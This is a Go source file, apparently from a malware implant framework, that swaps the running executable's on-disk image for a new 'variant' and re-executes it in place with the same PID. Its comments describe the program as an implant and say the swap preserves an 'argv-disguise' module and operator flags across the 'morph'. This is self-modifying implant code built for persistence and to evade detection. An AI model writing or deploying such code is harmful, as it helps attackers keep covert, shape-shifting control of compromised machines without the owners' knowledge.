//go:build unix

package morph

import (
	"fmt"
	"os"
	"path/filepath"
	"syscall"
)

// ReplaceSelfAndExec replaces the running executable's on-disk image with
// newBinary (which the caller must have already validated via Prepare) and
// re-executes it in place with syscall.Exec, preserving the original argv and
// environment. The process image is replaced (same PID); on success this call
// never returns.
//
// The swap uses the rename dance so it works even while the file is executing:
//  1. write the new bytes to a sibling temp file (same directory → same fs),
//  2. rename the live executable aside to <exe>.old (unlinks the dir entry; the
//     running text stays mapped by inode),
//  3. rename the temp file into the executable's path,
//  4. best-effort remove <exe>.old,
//  5. syscall.Exec the executable path.
//
// If any step before the exec fails, it rolls back and returns an error so the
// implant keeps running the old image.
func ReplaceSelfAndExec(newBinary []byte) error {
	exe, err := os.Executable()
	if err != nil {
		return fmt.Errorf("resolve self: %w", err)
	}
	if resolved, rerr := filepath.EvalSymlinks(exe); rerr == nil {
		exe = resolved
	}

	if err := installVariant(exe, newBinary); err != nil {
		return err
	}

	// Re-exec. Preserve os.Args verbatim so any argv-disguise (Module T) and
	// operator flags carry across the morph.
	if err := syscall.Exec(exe, os.Args, os.Environ()); err != nil {
		return fmt.Errorf("re-exec: %w", err)
	}
	return nil // unreachable on success
}

// installVariant replaces the file at exePath with newBinary using the rename
// dance so it works even while the file is executing:
//  1. stage the bytes at a sibling temp file (same dir → same filesystem),
//  2. move the current file aside to <exe>.old (unlinks the dir entry; a
//     running text segment stays mapped by inode),
//  3. rename the staged file into place,
//  4. best-effort remove <exe>.old.
//
// On any failure before step 3 completes it rolls back so the original file
// survives. It is factored out of ReplaceSelfAndExec so the filesystem logic
// is unit-testable without actually re-execing the test binary.
func installVariant(exePath string, newBinary []byte) error {
	dir := filepath.Dir(exePath)
	base := filepath.Base(exePath)
	tmp := filepath.Join(dir, "."+base+".new")
	old := exePath + ".old"

	if err := os.WriteFile(tmp, newBinary, 0o755); err != nil {
		return fmt.Errorf("stage new image: %w", err)
	}

	_ = os.Remove(old)
	if err := os.Rename(exePath, old); err != nil {
		_ = os.Remove(tmp)
		return fmt.Errorf("move current aside: %w", err)
	}
	if err := os.Rename(tmp, exePath); err != nil {
		// Roll back: restore the original executable.
		_ = os.Rename(old, exePath)
		_ = os.Remove(tmp)
		return fmt.Errorf("install new image: %w", err)
	}
	_ = os.Chmod(exePath, 0o755)
	_ = os.Remove(old)
	return nil
}
